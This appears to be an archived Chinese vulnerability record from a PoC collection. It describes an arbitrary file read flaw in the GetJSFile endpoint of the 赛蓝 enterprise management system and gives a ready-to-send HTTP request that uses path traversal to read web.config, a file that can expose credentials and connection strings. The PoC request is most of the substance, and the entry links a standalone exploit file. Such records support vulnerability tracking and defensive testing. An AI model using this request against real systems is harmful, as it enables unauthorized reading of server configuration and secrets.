---
title: 赛蓝企业管理系统 GetJSFile 任意文件读取漏洞
cve: ''
severity: 中危
type: Info-Disclosure
vendor: 赛蓝
product: 赛蓝企业管理系统
published: '2024-07-25'
poc: Public
language: http
source: https://isecurity.huawei.com/security/wiki/ips/detail?threatId=752930
biupoc_url: https://poc.biu.life/ti/S1cWjG8k9e-PEW-wFu4lYVx7Nf1TximN5KzHVzmI6EBKW8jwWrxYWvvrQnY9-nhQE3qF4uLkB0Juvwz_6YtOUivfYdJF_BMFKMzbhtJmXl5vK2_g42Q
references: []
---

# 赛蓝企业管理系统 GetJSFile 任意文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/S1cWjG8k9e-PEW-wFu4lYVx7Nf1TximN5KzHVzmI6EBKW8jwWrxYWvvrQnY9-nhQE3qF4uLkB0Juvwz_6YtOUivfYdJF_BMFKMzbhtJmXl5vK2_g42Q) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **漏洞类型**：Info-Disclosure
- **影响产品**：赛蓝企业管理系统
- **收录日期**：2024-07-25
- **PoC 状态**：Public

## 描述

赛蓝企业管理系统存在任意文件读取漏洞，该漏洞是由于GetJSFile接口对用户发送的请求验证不当导致的。

## PoC

```http
GET /Utility/GetJSFile?filePath=../web.config HTTP/1.1
Host: 
Accept: */*
Accept-Encoding: gzip
Accept-Language: en
Connection: keep-alive
User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 12_1_3) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.3.5 Safari/605.1.15
```

独立文件：[`pocs/2024/2024_赛蓝企业管理系统-getjsfile-任意文件读取漏洞.http`](../../pocs/2024/2024_赛蓝企业管理系统-getjsfile-任意文件读取漏洞.http)


## 参考链接

- 来源：https://isecurity.huawei.com/security/wiki/ips/detail?threatId=752930
- 无
